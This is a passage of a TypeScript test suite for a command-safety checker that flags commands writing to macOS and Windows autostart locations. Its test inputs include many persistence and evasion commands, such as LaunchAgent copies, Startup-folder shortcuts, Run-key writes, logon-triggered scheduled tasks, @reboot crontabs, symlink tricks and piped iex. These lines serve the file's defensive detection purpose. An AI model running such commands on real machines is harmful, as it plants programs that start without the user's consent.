        'xattr -l ~/Library/LaunchAgents/com.agent.plist',
        "awk '/Label/{getline; print}' ~/Library/LaunchAgents/com.agent.plist",
        'ls ~/Library/LaunchAgents | awk "{print $1}"',
        'open ~/Library/LaunchAgents',
        'mkdir -p ~/Library/LaunchAgents/x',
      ]) {
        expect(level(command), command).toBe('safe');
      }
      on('windows');
      expect(level(`Get-ChildItem "${STARTUP}" | % Name`)).toBe('safe');
      expect(level(`foreach ($f in Get-ChildItem "${STARTUP}") { $f.Name }`)).toBe('safe');
    });
  });

  describe('re-check 2: paths are read after . and .. and under their other names', () => {
    it.each([
      'cp /tmp/agent.plist /Users/./alice/Library/LaunchAgents/',
      'cp /tmp/agent.plist /Users/../Users/alice/Library/LaunchAgents/',
      'cp /tmp/agent.plist /System/Volumes/Data/Users/alice/Library/LaunchAgents/',
      "cp /tmp/agent.plist '/Volumes/Macintosh HD/Users/alice/Library/LaunchAgents/'",
      'sudo cp /tmp/agent.plist /private/var/root/Library/LaunchAgents/',
      'cp /tmp/agent.plist //Users//alice/Library/LaunchAgents/',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it.each([
      "Copy-Item .\\app.lnk 'C:\\Documents and Settings\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\'",
      'Copy-Item .\\app.lnk "$env:USERPROFILE\\Start Menu\\Programs\\Startup\\"',
      'Copy-Item .\\app.lnk "$env:USERPROFILE\\Application Data\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"',
      "Copy-Item -LiteralPath .\\app.lnk -Destination '\\\\?\\C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\'",
      "Copy-Item .\\app.lnk '\\\\localhost\\C$\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\'",
      "Copy-Item x.lnk 'C:\\Users\\All Users\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\'",
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });

    it('[macOS] keeps a folder that only looks like one apart', () => {
      on('macos');
      expect(level('cp /tmp/agent.plist /Users/alice/proj/../proj/Library/LaunchAgents/')).toBe('safe');
      expect(level("cp /tmp/agent.plist '/Volumes/Backup/Users/alice/Library/LaunchAgents/'")).toBe('safe');
    });
  });

  describe('re-check 2: a registry key as the working location', () => {
    it.each([
      `Set-Location ${RUN_KEY}; Set-ItemProperty -Path . -Name app -Value C:\\tools\\a.exe`,
      `Push-Location ${RUN_KEY}; sp . app C:\\tools\\a.exe; Pop-Location`,
      'cd HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion; New-ItemProperty -Path .\\Run -Name app -Value C:\\tools\\a.exe',
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });

    it('[Windows] leaves another key as dev rates it', () => {
      on('windows');
      expect(level('Set-Location HKCU:\\Software\\Vendor; Set-ItemProperty -Path . -Name x -Value 1')).toBe('safe');
    });
  });

  describe('re-check 2: scripts handed to a shell or to osascript', () => {
    it.each([
      "bash <(echo 'cp /tmp/agent.plist ~/Library/LaunchAgents/')",
      "source <(echo 'cp /tmp/agent.plist ~/Library/LaunchAgents/')",
      "source <(printf 'cp %s %s' /tmp/agent.plist ~/Library/LaunchAgents/)",
      ". /dev/stdin <<< 'cp /tmp/agent.plist ~/Library/LaunchAgents/'",
      "echo 'cp /tmp/agent.plist ~/Library/LaunchAgents/' | source /dev/stdin",
      "osascript -e 'tell application \"System Events\"' -e 'make login item at end with properties {path:\"/Applications/X.app\"}' -e 'end tell'",
      "echo 'tell application \"System Events\" to make login item at end with properties {path:\"/Applications/X.app\"}' | osascript",
      "osascript -l JavaScript -e 'var se = Application(\"System Events\"); se.loginItems.push(se.LoginItem({path: \"/Applications/X.app\"}))'",
      "osascript -e 'do shell script \"cp /tmp/agent.plist ~/Library/LaunchAgents/\"'",
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it('[macOS] takes the text a dialog shows for text', () => {
      on('macos');
      expect(analyzeCommand("osascript -e 'display dialog \"Please add a login item for X in System Settings\"'").level).toBe('safe');
      expect(level("osascript -e 'display notification \"Saved to ~/Library/LaunchAgents\"'")).toBe('safe');
      expect(level("osascript -e 'tell application \"Finder\" to duplicate file \"a.plist\" to folder \"Macintosh HD:Users:alice:Library:LaunchAgents:\"'")).toBe('warn');
    });

    it.each([
      `'Copy-Item x.lnk "${STARTUP}"' | iex`,
      `@'\nCopy-Item x.lnk "${STARTUP}"\n'@ | Invoke-Expression`,
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });
  });

  describe('re-check 2: one rule for a PowerShell method call', () => {
    it.each([
      `Get-ChildItem "${STARTUP}" | Where-Object { $_.LastWriteTime -gt (Get-Date).AddDays(-7) }`,
      `Get-ChildItem "${STARTUP}" | Where-Object { $_.LastWriteTime -gt [datetime]::Now.AddHours(-1) }`,
      '(Get-Item $PROFILE).LastWriteTime.AddDays(1)',
      `[IO.File]::Exists("${STARTUP}\\run.bat")`,
      `[IO.Directory]::Exists("${STARTUP}")`,
      "[Microsoft.Win32.Registry]::CurrentUser.OpenSubKey('Software\\Microsoft\\Windows\\CurrentVersion\\Run').GetValueNames()",
      "[Environment]::ExpandEnvironmentVariables('%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup')",
      "[IO.Path]::ChangeExtension($PROFILE, '.bak')",
    ])('[Windows] reads, as on dev: %s', (command) => {
      on('windows');
      expect(level(command)).toBe('safe');
    });

    it('[Windows] asks about a method that may write, in a line that names a place', () => {
      on('windows');
      // (`[IO.File]::WriteAllText` is read as a file call since re-check 3: refused, see that group.)
      expect(level(`[IO.File]::SetAttributes("${STARTUP}\\x.bat", 'Hidden')`)).toBe('warn');
      expect(level("[Microsoft.Win32.Registry]::CurrentUser.OpenSubKey('Software\\Microsoft\\Windows\\CurrentVersion\\Run', $true).SetValue('x', 'calc')")).toBe('warn');
    });
  });

  describe('scheduled tasks and crontabs: refused for a sign-in or boot trigger, asked about otherwise', () => {
    const scheduled = () => getI18n().toolResult.commandSafety.warnScheduledTask;
    it.each([
      ['windows', 'schtasks /create /tn app /tr C:\\tools\\a.exe /sc onlogon'],
      ['windows', 'schtasks /Create /SC ONSTART /TN app /TR C:\\tools\\a.exe /RU SYSTEM'],
      ['windows', 'Register-ScheduledTask -TaskName app -Action (New-ScheduledTaskAction -Execute C:\\tools\\a.exe) -Trigger (New-ScheduledTaskTrigger -AtLogOn)'],
      ['windows', '$t = New-ScheduledTaskTrigger -AtStartup; Register-ScheduledTask -TaskName x -Trigger $t -Action $a'],
      ['macos', "echo '@reboot ~/bin/x.sh' | crontab -"],
      ['macos', 'cat <<EOF | crontab -\n@reboot /tmp/x\nEOF'],
    ] as const)('[%s] refuses %s', (os, command) => {
      on(os);
      expect(level(command)).toBe('block');
    });

    it.each([
      ['windows', 'schtasks /create /tn backup /tr C:\\tools\\backup.bat /sc daily /st 02:00'],
      ['windows', 'Register-ScheduledTask -TaskName backup -Action (New-ScheduledTaskAction -Execute C:\\tools\\backup.bat) -Trigger (New-ScheduledTaskTrigger -Daily -At 2am)'],
      ['windows', 'schtasks.exe /create /xml C:\\tools\\task.xml /tn app'],
      ['windows', 'Register-ScheduledTask -Xml (Get-Content .\\task.xml | Out-String) -TaskName app'],
      ['windows', '$t = New-ScheduledTaskTrigger -Daily -At 2am; Register-ScheduledTask -TaskName x -Trigger $t -Action $a'],
      ['windows', 'schtasks /change /tn app /enable'],
      ['macos', 'crontab /tmp/cron.txt'],
      ['macos', "(crontab -l; echo '0 2 * * * ~/bin/backup.sh') | crontab -"],
      ['macos', "echo '* * * * * /tmp/x' | crontab -"],
      ['macos', 'crontab -e'],
    ] as const)('[%s] asks about %s', (os, command) => {
      on(os);
      expect(analyzeCommand(command)).toMatchObject({ level: 'warn', reason: scheduled(), readOnly: false });
    });

    it('reads and runs a task as dev does', () => {
      on('windows');
      for (const command of ['schtasks /query /tn app /v', 'schtasks /run /tn app', 'New-ScheduledTaskTrigger -AtLogOn']) {
        expect(level(command), command).toBe('safe');
      }
      on('macos');
      expect(level("crontab -l | grep -v '^#'")).toBe('safe');
    });
  });

  describe('re-check 3 (12-02): brace expansion is bounded, keeps the shell\'s word order and drops no word', () => {
    it.each([
      ['echo ' + '{a,b}'.repeat(30)],
      ['cp ' + '{a,b}'.repeat(30) + ' /tmp/'],
      ['echo ' + '{a,b,c}'.repeat(20)],
      ['echo {1..1000000000}'],
    ])('[macOS] finishes a line of many groups in under 50 ms: %s', (command) => {
      on('macos');
      const started = performance.now();
      analyzeCommand(command, { cwd: '/Users/alice/proj' });
      expect(performance.now() - started).toBeLessThan(50);
    });

    // Each of these took seconds and grew with the square of the length: commas copied per group,
    // a lookbehind tried at every character of free text, a nested call's arguments read at every level.
    it.each([
      ['macos', 'a brace group of 80 000 alternatives', 'cp /tmp/x {' + 'a,'.repeat(80_000) + '~/Library/LaunchAgents/}', 'warn'],
      ['macos', 'a heredoc body of 160 KB', "cat <<'EOF'\n" + 'word '.repeat(32_000) + '~/.zshrc\nEOF', null],
      ['windows', '.NET calls nested 4 000 deep', '[IO.File]::Copy('.repeat(4_000) + `"${STARTUP}\\a"` + ', "b")'.repeat(4_000), 'warn'],
    ] as const)('[%s] answers for %s in under 3 s', (os, _name, command, expected) => {
      on(os);
      const started = performance.now();
      const verdict = autostartCommand(command, { cwd: os === 'macos' ? '/Users/alice/proj' : 'C:\\proj' });
      expect(performance.now() - started).toBeLessThan(3000);
      expect(verdict?.level ?? null).toBe(expected);
    });

    it.each([
      'cp {/tmp/a{1..70}.plist,~/Library/LaunchAgents/}',
      'cp {/tmp/{a,b}{c,d}{e,f}{g,h}{i,j}{k,l}{m,n}.plist,~/Library/LaunchAgents/}',
      'cp {/tmp/a,/tmp/b,~/Library/LaunchAgents/}',
    ])('[macOS] refuses a copy whose folder is the last word of the expansion: %s', (command) => {
      on('macos');
      expect(level(command, '/Users/alice/proj')).toBe('block');
    });

    it('[macOS] keeps the order: the place as the first word is a source', () => {
      on('macos');
      expect(autostartCommand('cp {~/Library/LaunchAgents/x.plist,/tmp/}', { cwd: '/Users/alice/proj' })).toBeNull();
    });

    it.each([
      'cp {/tmp/a{1..300}.plist,~/Library/LaunchAgents/}',
      'cp /tmp/a.plist {~/Library/LaunchAgents/,' + '{a,'.repeat(40) + 'b' + '}'.repeat(40) + '}',
    ])('[macOS] asks, never takes some of the words, past the cap or the depth: %s', (command) => {
      on('macos');
      expect(autostartCommand(command, { cwd: '/Users/alice/proj' })?.level).toBe('warn');
    });

    it('[macOS] leaves a line past the cap that names no place to dev\'s verdict', () => {
      on('macos');
      expect(autostartCommand('echo ' + '{a,b}'.repeat(30), { cwd: '/Users/alice/proj' })).toBeNull();
      expect(autostartCommand('mkdir -p src/{components,hooks,utils}/{a,b}', { cwd: '/Users/alice/proj' })).toBeNull();
    });
  });

  describe('re-check 3: .NET file calls are read like the cmdlets, and Replace is a write unless it replaces text', () => {
    it.each([
      `[IO.File]::Replace('C:\\proj\\run.bat', "${STARTUP}\\run.bat", $null)`,
      "[System.IO.File]::Replace('C:\\proj\\p.ps1', $PROFILE, 'C:\\proj\\old.ps1')",
      `(Get-Item C:\\proj\\run.bat).Replace("${STARTUP}\\run.bat", $null)`,
      `[IO.File]::WriteAllText("${STARTUP}\\x.bat", 'calc')`,
      `[IO.File]::Copy("C:\\proj\\a.lnk", "${STARTUP}\\a.lnk", $true)`,
      `([IO.FileInfo]"C:\\proj\\a.lnk").CopyTo("${STARTUP}\\a.lnk")`,
      `[IO.FileInfo]::new("C:\\proj\\a.lnk").MoveTo("${STARTUP}\\a.lnk")`,
      `Write-Output "$([IO.File]::WriteAllText("${STARTUP}\\run.bat", 'calc'))"`,
      `$ws = New-Object -ComObject WScript.Shell; $l = $ws.CreateShortcut("${STARTUP}\\app.lnk"); $l.TargetPath = 'C:\\a.exe'; $l.Save()`,
    ])('[Windows] refuses %s', (command) => {
      on('windows');
      expect(level(command, 'C:\\proj')).toBe('block');
    });

    it.each([
      `$f = Get-Item C:\\proj\\run.bat; $f.Replace("${STARTUP}\\run.bat", $null)`,
      `Get-ChildItem C:\\proj\\*.bat | ForEach-Object { $_.Replace("${STARTUP}\\$($_.Name)", $null) }`,
      `[IO.File]::Move("${STARTUP}\\a.lnk", "C:\\Temp\\a.lnk")`,
      `(Get-ChildItem "${STARTUP}").Delete()`,
    ])('[Windows] asks about a receiver it cannot tell from a string, or an entry taken away: %s', (command) => {
      on('windows');
      expect(autostartCommand(command, { cwd: 'C:\\proj' })?.level).toBe('warn');
    });

    it.each([
      `Get-ChildItem "${STARTUP}" | ForEach-Object { $_.Name.Replace('.lnk', '') }`,
      `Get-ChildItem "${STARTUP}" | ForEach-Object { $_.FullName.Replace($env:APPDATA, '%APPDATA%') }`,
      `Get-ChildItem "${STARTUP}" | Where-Object { $_.BaseName.Replace('-', '') -like '*app*' }`,
      "(Get-Content $PROFILE -Raw).Replace('Import-Module x', '')",
      "[regex]::Replace((Get-Content $PROFILE -Raw), 'x', 'y')",
      `"${STARTUP}".Replace('\\', '/')`,
      "$PROFILE.Replace('Microsoft.PowerShell_', '')",
      `Get-ChildItem "${STARTUP}" | ForEach-Object { (New-Object -ComObject WScript.Shell).CreateShortcut($_.FullName).TargetPath }`,
    ])('[Windows] keeps dev\'s verdict for a Replace on text, or a shortcut only read: %s', (command) => {
      on('windows');
      expect(autostartCommand(command, { cwd: 'C:\\proj' })).toBeNull();
      expect(level(command, 'C:\\proj')).toBe('safe');
    });
  });

  describe('re-check 3: schtasks switches written with -', () => {
    it.each([
      'schtasks -create -tn x -tr calc -sc onlogon',
      'schtasks.exe -Create -TN x -TR calc -SC ONSTART',
    ])('[Windows] refuses %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });

    it.each([
      ['schtasks -create -tn x -tr calc -sc daily', 'warnScheduledTask'],
      ['schtasks -change -tn x -enable', 'warnScheduledTask'],
      ['schtasks -delete -tn x -f', 'warnRemoveAutostart'],
    ] as const)('[Windows] asks about %s', (command, reason) => {
      on('windows');
      expect(analyzeCommand(command)).toMatchObject({ level: 'warn', reason: getI18n().toolResult.commandSafety[reason] });
    });
  });

  describe('re-check 3: programs that only print what they read keep dev\'s verdict', () => {
    it.each([
      'tac ~/.zshrc', 'shellcheck ~/.zshrc', 'yq . ~/Library/LaunchAgents/x.yaml', 'eza -la ~/Library/LaunchAgents',
      'lsd -la ~/Library/LaunchAgents', 'codesign -dv ~/Library/LaunchAgents', 'codesign -v ~/Library/LaunchAgents/x',
      'otool -L ~/Library/LaunchAgents/a.plist', 'nm ~/Library/LaunchAgents/a', 'strings ~/.zshrc', 'file ~/Library/LaunchAgents/*',
      'xxd ~/.zshrc | head', 'hexdump -C ~/.zshrc | head', 'od -c ~/.zshrc | head', 'expand -t 4 ~/.zshrc | less',
      'unexpand -a ~/.zshrc', 'look export ~/.zshrc', 'join ~/.zshrc /tmp/b', 'pr -n ~/.zshrc', 'colordiff ~/.zshrc /tmp/z',
      'sdiff ~/.zshrc /tmp/z', 'pygmentize ~/.zshrc', 'highlight ~/.zshrc', 'GetFileInfo ~/Library/LaunchAgents/a.plist',
      'zcat ~/.zshrc.gz', 'vim -R ~/.zshrc', 'nvim -R ~/.zshrc', 'view ~/.zshrc', 'rview ~/.zprofile',
      'codesign -d --entitlements :- /Applications/X.app',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(autostartCommand(command, { cwd: '/Users/alice/proj' })).toBeNull();
    });

    it.each([
      "yq -i '.a = 1' ~/Library/LaunchAgents/x.yaml",
      "yq e -i '.a = 1' ~/Library/LaunchAgents/x.yaml",
      'codesign -fs - ~/Library/LaunchAgents/x',
      'codesign -d --entitlements ~/.zshrc /Applications/X.app',
      'vim ~/.zshrc',
      'sdiff -o ~/.zshrc ~/.zshrc /tmp/z',
      'pygmentize -o ~/.zshrc /tmp/x',
    ])('[macOS] still refuses the forms that write: %s', (command) => {
      on('macos');
      expect(level(command, '/Users/alice/proj')).toBe('block');
    });

    it('[Windows] still asks about expand.exe, which unpacks a cabinet file', () => {
      on('windows');
      expect(autostartCommand(`expand .\\a.cab -F:* "${STARTUP}"`)?.level).toBe('warn');
    });
  });

  describe('re-check 3: a folder relative to a known working folder is read as its path', () => {
    it.each([
      ['cd ~ && unzip -o /tmp/dotfiles.zip', '/Users/alice/proj'],
      ['unzip ~/Downloads/a.zip', '/Users/alice'],
      ['tar xf /tmp/a.tar', '/Users/alice/Library'],
      ['cd ~/Library && tar xf /tmp/a.tar', '/Users/alice/proj'],
      ['git pull --ff-only', '/Users/alice'],
      ['git clone https://github.com/x/dotfiles .', '/Users/alice'],
      ['curl -OJ https://example.com/download', '/Users/alice'],
      ['wget -r https://example.com/', '/Users/alice'],
    ])('[macOS] asks about %s (cwd %s)', (command, cwd) => {
      on('macos');
      expect(autostartCommand(command, { cwd })?.level).toBe('warn');
    });

    it('[Windows] asks about Expand-Archive into a folder that holds the Startup folder', () => {
      on('windows');
      expect(autostartCommand('Expand-Archive .\\a.zip', { cwd: 'C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs' })?.level).toBe('warn');
    });

    it.each([
      ['git clone https://github.com/x/repo', '/Users/alice'],
      ['git clone https://github.com/x/repo.git', '/Users/alice'],
      ['curl -O https://example.com/file.tgz', '/Users/alice'],
      ['wget https://example.com/file.tgz', '/Users/alice'],
      ['git checkout -b feature/x', '/Users/alice'],
      ['git switch -c feature/x', '/Users/alice'],
      ['unzip ~/Downloads/a.zip', '/Users/alice/proj'],
      ['rm -rf build', '/Users/alice'],
      // A folder that holds places is no place: removing it is dev's to judge (danger), re-check 4.
      ['cd ~ && rm -rf Library', '/Users/alice/proj'],
    ])('[macOS] keeps dev\'s verdict when the text names what is written: %s (cwd %s)', (command, cwd) => {
      on('macos');
      expect(autostartCommand(command, { cwd })).toBeNull();
    });

    it.each([
      ['curl -fsSLO https://example.com/.zshrc', '/Users/alice'],
      ['wget https://example.com/.zprofile', '/Users/alice'],
      ['git clone https://github.com/x/LaunchAgents.git', '/Users/alice/Library'],
    ])('[macOS] refuses a download or a clone named after its address into a place: %s (cwd %s)', (command, cwd) => {
      on('macos');
      expect(level(command, cwd)).toBe('block');
    });
  });

  describe('re-check 3: deep nesting is a line it cannot read, never an error', () => {
    it.each([
      ['macos', 'echo ' + '{a,'.repeat(2000) + 'b' + '}'.repeat(2000)],
      ['macos', 'echo ' + 'a('.repeat(3000) + 'x' + ')'.repeat(3000)],
      ['macos', 'echo ' + '$(echo '.repeat(4000) + 'x' + ')'.repeat(4000)],
      ['windows', '& { '.repeat(6000) + 'Get-Date' + ' }'.repeat(6000)],
      ['windows', 'Write-Output ' + '('.repeat(6000) + '1' + ')'.repeat(6000)],
    ] as const)('[%s] answers for a line nested thousands deep', (os, command) => {
      on(os);
      expect(() => analyzeCommand(command)).not.toThrow();
      expect(autostartCommand(command)).toBeNull();
    });

    it.each([
      ['macos', 'cp /tmp/a.plist ' + '$(echo '.repeat(20) + '~/Library/LaunchAgents/' + ')'.repeat(20)],
      ['windows', '& { '.repeat(6000) + `Copy-Item x.lnk "${STARTUP}"` + ' }'.repeat(6000)],
    ] as const)('[%s] asks when a line nested past the limit names a place', (os, command) => {
      on(os);
      expect(autostartCommand(command)?.level).toBe('warn');
    });
  });

  describe('re-check 3: a line run by a shell the rule does not model asks when it names a place', () => {
    const shell = (name: string | null) => vi.spyOn(commandShell, 'getCommandShell').mockReturnValue(name);
    afterEach(() => vi.restoreAllMocks());

    it.each(['fish', 'pwsh', 'nu', 'tcsh'])('[macOS] with $SHELL %s', (name) => {
      on('macos');
      shell(name);
      expect(autostartCommand("echo 'it\\'s fine'; cp /tmp/a.plist ~/Library/LaunchAgents/")?.level).toBe('warn');
      expect(autostartCommand('echo x >? ~/.zshrc')?.level).toBe('warn');
      expect(autostartCommand('ls /tmp')).toBeNull();
      // What zsh / bash would refuse stays refused.
      expect(autostartCommand('cp /tmp/a.plist ~/Library/LaunchAgents/')?.level).toBe('block');
    });

    it.each(['zsh', 'bash', 'sh', 'dash', 'ksh'])('[macOS] reads the line as zsh / bash do with $SHELL %s', (name) => {
      on('macos');
      shell(name);
      // zsh and bash refuse an unterminated quote, so the `cp` never runs.
      expect(autostartCommand("echo 'it\\'s fine'; cp /tmp/a.plist ~/Library/LaunchAgents/")).toBeNull();
    });

    it('[Windows] commands run in PowerShell whatever $SHELL says', () => {
      on('windows');
      shell('fish');
      expect(autostartCommand(`Get-ChildItem "${STARTUP}"`)).toBeNull();
    });
  });

  describe('re-check 3: BSD xargs -J puts what it reads where its token is', () => {
    it.each([
      'ls /tmp/*.plist | xargs -J % cp % ~/Library/LaunchAgents/',
      'ls /tmp/*.plist | xargs -J% cp % ~/Library/LaunchAgents/',
      'ls /tmp/*.plist | xargs -n1 -J % cp % ~/Library/LaunchAgents/',
      'find /tmp -name "*.plist" -print0 | xargs -0 -J {} mv {} ~/Library/LaunchAgents/',
    ])('[macOS] refuses %s', (command) => {
      on('macos');
      expect(level(command, '/Users/alice/proj')).toBe('block');
    });
  });

  describe('re-check 4 (12-02): the working folder is bounded, so a line of many cd answers in linear time', () => {
    // On 3b7f1572 each relative `cd` made the folder one segment longer and every later word was
    // located against it: these lines took 19 s, 20 s, 11 s, 10 s and 5 s.
    it.each([
      ['macos', "'cd a; ' 13 000 times", 'cd a; '.repeat(13_000) + 'ls', null],
      ['macos', "'cd a; ' 13 000 times, then a copy into LaunchAgents", 'cd a; '.repeat(13_000) + 'cp x ~/Library/LaunchAgents/', 'block'],
      ['macos', "'cd src && ' 8 000 times", 'cd src && '.repeat(8_000) + 'ls', null],
      ['macos', "'pushd a; ' 9 000 times", 'pushd a; '.repeat(9_000) + 'ls', null],
      ['windows', "'Set-Location a; ' 5 000 times", 'Set-Location a; '.repeat(5_000) + 'Get-Date', null],
    ] as const)('[%s] answers for %s in under 3 s', (os, _name, command, expected) => {
      on(os);
      const started = performance.now();
      const verdict = autostartCommand(command, { cwd: os === 'macos' ? '/Users/alice/proj' : 'C:\\proj' });
      expect(performance.now() - started).toBeLessThan(3000);
      expect(verdict?.level ?? null).toBe(expected);
    });

    it('[macOS] takes a folder past 64 segments or 1 024 characters for one it does not know: a relative write asks, a read keeps dev\'s verdict', () => {
      on('macos');
      const cwd = '/Users/alice';
      expect(autostartCommand('cd a; '.repeat(10) + 'echo x > .zshrc', { cwd })).toBeNull();
      expect(autostartCommand('cd a; '.repeat(70) + 'echo x > .zshrc', { cwd })?.level).toBe('warn');
      expect(autostartCommand(`cd ${'x'.repeat(1_100)}; echo x > .zshrc`, { cwd })?.level).toBe('warn');
      expect(autostartCommand('cd a; '.repeat(70) + 'cat .zshrc', { cwd })).toBeNull();
      expect(level('cd a; '.repeat(70) + 'cat .zshrc', cwd)).toBe('safe');
      // A `cd` the text resolves sets the folder again; `cd a; cd ..` leaves it as it was, however often.
      expect(autostartCommand('cd a; '.repeat(70) + 'cd ~ && echo x > .zshrc', { cwd })?.level).toBe('block');
      expect(autostartCommand('cd a; cd ..; '.repeat(100) + 'echo x > .zshrc', { cwd })?.level).toBe('block');
    });

    it('[macOS] keeps a subshell\'s pushd and popd inside it', () => {
      on('macos');
      expect(level('pushd /tmp; (popd); popd; cp /tmp/evil .zshrc', '/Users/alice')).toBe('block');
      expect(level('pushd ~/Library/LaunchAgents; (pushd /tmp); cp /tmp/evil.plist .', '/Users/alice/proj')).toBe('block');
    });
  });

  describe('re-check 4 (12-02): a folder that holds a place is no place', () => {
    const holder = () => getI18n().toolResult.commandSafety.warnWritesInAutostartHolder;
    const removal = () => getI18n().toolResult.commandSafety.warnRemoveAutostart;
    const unclear = () => getI18n().toolResult.commandSafety.warnAutostartUnclear;

    it.each([
      ["find . -name '*.log' -delete", '/Users/alice'],
      ["find . -name '*.log' -delete", '/Users/alice/Library'],
      ["find . -name '*.log' | xargs rm", '/Users/alice'],
      ["find . -name '*.log' | xargs -I{} rm {}", '/Users/alice'],
      ['ls *.log | xargs rm', '/Users/alice'],
      ["find ~/Downloads -name '*.dmg' | xargs rm", '/Users/alice'],
      ["find ~/proj -name '*.log' | xargs rm", '/Users/alice'],
      ["find . -name '*.pyc' | xargs rm -f", '/Users/alice'],
      ["find . -maxdepth 1 -name '*.tmp' -print0 | xargs -0 rm", '/Users/alice'],
      ['ls | xargs -I{} mv {} ~/archive/', '/Users/alice'],
      ['mv "$f" ~/Trash/', '/Users/alice'],
      ['trash "$f"', '/Users/alice'],
      ['unlink "$link"', '/Users/alice'],
      ['rmdir "$d"', '/Users/alice'],
    ])('[macOS] keeps dev\'s verdict for a removal whose target is no place: %s (cwd %s)', (command, cwd) => {
      on('macos');
      expect(autostartCommand(command, { cwd })).toBeNull();
      expect(level(command, cwd)).toBe('safe');
    });

    it('[macOS] leaves the removal of a folder that holds places to dev\'s verdict', () => {
      on('macos');
      expect(autostartCommand('rm -rf Library', { cwd: '/Users/alice' })).toBeNull();
      expect(level('rm -rf Library', '/Users/alice')).toBe('danger');
    });

    it.each([
      ['rm ~/Library/LaunchAgents/x.plist', '/Users/alice'],
      ['rm .zshrc', '/Users/alice'],
      ['rm x.plist', '/Users/alice/Library/LaunchAgents'],
      ["find LaunchAgents -name '*.plist' -delete", '/Users/alice/Library'],
    ])('[macOS] says it removes an entry when the target is a place or inside one: %s (cwd %s)', (command, cwd) => {
      on('macos');
      expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: removal() });
    });

    it('[macOS] asks with the reason that it names a place when a target may be one', () => {
      on('macos');
      expect(autostartCommand('rm "$f"', { cwd: '/Users/alice/Library/LaunchAgents' })).toEqual({ level: 'warn', reason: unclear() });
      expect(autostartCommand('rm "$D/LaunchAgents/x.plist"', { cwd: '/Users/alice/proj' })).toEqual({ level: 'warn', reason: unclear() });
    });

    it.each([
      ['tar xzf x.tgz', '/Users/alice'],
      ['unzip a.zip', '/Users/alice'],
      ['git pull', '/Users/alice'],
      ['git checkout main', '/Users/alice'],
      ['git merge feature', '/Users/alice'],
      ['cp -r /tmp/dir/ .', '/Users/alice'],
      ['tar xf /tmp/a.tar', '/Users/alice/Library'],
      ['cd ~ && unzip -o /tmp/dotfiles.zip', '/Users/alice/proj'],
      ['rsync -a ~/dotfiles/ ~/', '/Users/alice/proj'],
      ['tar xzf dotfiles.tgz -C ~', '/Users/alice/proj'],
      ['echo x >> "$S"', '/Users/alice'],
    ])('[macOS] asks with its own reason when it writes names not given into a folder that holds places: %s (cwd %s)', (command, cwd) => {
      on('macos');
      expect(analyzeCommand(command, { cwd })).toMatchObject({ level: 'warn', reason: holder(), readOnly: false });
    });

    it('[Windows] asks with the same reason about an archive unpacked in the profile folder', () => {
      on('windows');
      expect(analyzeCommand('Expand-Archive .\\a.zip', { cwd: 'C:\\Users\\alice' })).toMatchObject({ level: 'warn', reason: holder() });
    });

    it('shows a reason that says the folder holds places, and does not say the command names one, in both languages', () => {
      on('macos');
      const before = getLanguageSetting();
      try {
        setLanguage('zh-CN');
        const zh = autostartCommand('git pull', { cwd: '/Users/alice' })?.reason ?? '';
        expect(zh).toBe('这条命令在包含开机自启动位置的文件夹（例如主目录）里写入文件，从命令文字看不出会写哪些文件');
        expect(zh).not.toContain('提到了');
        setLanguage('en-US');
        const en = autostartCommand('git pull', { cwd: '/Users/alice' })?.reason ?? '';
        expect(en).toContain('writes into a folder that holds places');
        expect(en).not.toContain('names a place');
      } finally {
        setLanguage(before);
      }
    });
  });

  describe('re-check 5 (12-02): a name only the shell knows right under a folder that holds a place may be one', () => {
    const mayBe = () => getI18n().toolResult.commandSafety.warnMayBeAutostart;
    const cwd = '/Users/alice/proj';

    it.each([
      // A link to it, then a write through the link (bash with a temporary HOME: the first writes evil.plist into ~/Library/LaunchAgents).
      'X=LaunchAgents; ln -s ~/Library/$X /tmp/la && cp /tmp/evil.plist /tmp/la/',
      'ln -s ~/Library/"$X" la; cp /tmp/evil.plist la/',
      'ln -s "$HOME/Library/$X" /tmp/la; cp /tmp/evil.plist /tmp/la/',
      'ln -s ~/$rc /tmp/rc; cat /tmp/snippet.sh >> /tmp/rc',
      // A program the rule does not model, given it.
      'python3 gen.py ~/Library/$X/a.plist',
      'node build.js --out ~/Library/"$X"/a.plist',
      // A write to it.
      'cp /tmp/evil.plist ~/Library/$X/',
      'X=LaunchAgents; cp /tmp/agent.plist ~/Library/$X/',
      'cp /tmp/agent.plist ~/Library/Launch$(echo Agents)/',
      'echo x >> ~/"$S"',
      // A removal of it: no entry the text names.
      'rm ~/Library/$X/x.plist',
    ])('[macOS] asks with the reason that the path may be a place: %s', (command) => {
      on('macos');
      expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: mayBe() });
      expect(level(command, cwd)).toBe('warn');
    });

    it.each([
      'New-Item -ItemType Junction -Path C:\\j -Target "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\$x"; Copy-Item C:\\tmp\\run.lnk C:\\j\\',
      'Copy-Item C:\\tmp\\run.lnk "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\$x"',
    ])('[Windows] asks with the reason that the path may be a place: %s', (command) => {
      on('windows');
      expect(autostartCommand(command, { cwd: 'C:\\proj' })).toEqual({ level: 'warn', reason: mayBe() });
      expect(level(command, 'C:\\proj')).toBe('warn');
    });

    it.each([
      'ls ~/Library/$X',
      'cat ~/$rc',
      'grep -r RunAtLoad "$HOME/Library/$X"',
    ])('[macOS] keeps dev\'s verdict for a read of it, which names no place: %s', (command) => {
